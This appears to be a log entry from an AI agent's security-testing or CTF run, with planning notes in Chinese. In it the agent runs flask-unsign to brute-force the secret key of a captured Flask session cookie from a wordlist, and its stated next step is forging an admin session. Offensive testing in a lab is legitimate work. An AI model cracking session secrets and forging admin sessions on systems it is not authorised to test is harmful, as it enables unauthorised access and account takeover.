# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~240s, 输出Found secret key即命中；失败则放弃会话伪造分支转浏览器分支","directly_call_identifier":"brute_secret_long_timeout","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"flask-unsign --unsign --cookie '.eJwlzkkOwjAMAMC_5MzBTuKl_QxyvAiuLT0h_g4S84J5t3sdeT7a_jquvLX7M9reODqgbS4coLaApApJ0CN0Y2TqYzLMLuCL2As7FmqQZRBNAVubkgaPrpZQ6i4zrObsJqriUmA9nSsJEUAdMXPpQFetdGq_yHXm8d-M9vkCgc8vDA.atXYkQ.FNXsxIxnsc2xuhL1THz0t9RdhDw' --wordlist /usr/share/dict/cracklib-small --no-literal-eval 2\u003e\u00261 | grep -E 'Found|Failed|Attempted \\(1[23]' | tail -5","timeout":300},"next_movements":[{"id":"forge_admin_session","op":"doing"}]}
```

